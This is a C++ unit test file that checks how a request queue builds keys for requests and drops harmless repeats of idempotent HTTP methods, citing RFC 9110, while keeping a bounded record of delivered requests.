TEST(QueuedDuplicates, AnyPartOfTheRequestMakesAnother) {
  const uint64_t base = keyOf("PUT", "https://s.example/p", "k", "{\"p\":1}", "");
  EXPECT_NE(base, keyOf("POST", "https://s.example/p", "k", "{\"p\":1}", ""));
  EXPECT_NE(base, keyOf("PUT", "https://s.example/q", "k", "{\"p\":1}", ""));
  EXPECT_NE(base, keyOf("PUT", "https://s.example/p", "j", "{\"p\":1}", ""));
  EXPECT_NE(base, keyOf("PUT", "https://s.example/p", "k", "{\"p\":2}", ""));
  EXPECT_NE(base, keyOf("PUT", "https://s.example/p", "k", "{\"p\":1}", "/x"));
}

TEST(QueuedDuplicates, PartsDoNotRunIntoEachOther) {
  EXPECT_NE(RequestKey().add("ab").add("c").value(), RequestKey().add("a").add("bc").value());
  EXPECT_NE(RequestKey().add("").add("a").value(), RequestKey().add("a").add("").value());
}

// RFC 9110 9.2.2: sending one of these twice does what sending it once does. A POST or a PATCH may count each one.
TEST(QueuedDuplicates, ARepeatOfADownloadGetHeadPutOrDeleteIsDropped) {
  EXPECT_TRUE(repeatIsHarmless("GET", /*download=*/true));
  EXPECT_TRUE(repeatIsHarmless("GET", false));
  EXPECT_TRUE(repeatIsHarmless("HEAD", false));
  EXPECT_TRUE(repeatIsHarmless("PUT", false));
  EXPECT_TRUE(repeatIsHarmless("DELETE", false));
}

TEST(QueuedDuplicates, APostOrPatchAlwaysGoes) {
  EXPECT_FALSE(repeatIsHarmless("POST", false));
  EXPECT_FALSE(repeatIsHarmless("PATCH", false));
  EXPECT_FALSE(repeatIsHarmless("put", false));  // methods are case-sensitive (RFC 9110 9.1): not one we know
}

TEST(QueuedDuplicates, TheDeliveredRequestsAreRememberedUpToTheCapacity) {
  DeliveredRequests delivered;
  EXPECT_FALSE(delivered.contains(7));
  delivered.add(7);
  EXPECT_TRUE(delivered.contains(7));
  EXPECT_FALSE(delivered.contains(8));
  for (uint64_t k = 100; k < 100 + DeliveredRequests::kCapacity; k++) delivered.add(k);
  // Full: the first ones stay, a new one is not remembered (its repeat goes again, as before this check).
  EXPECT_TRUE(delivered.contains(7));
  EXPECT_TRUE(delivered.contains(100 + DeliveredRequests::kCapacity - 2));
  EXPECT_FALSE(delivered.contains(100 + DeliveredRequests::kCapacity - 1));
}

}  // namespace
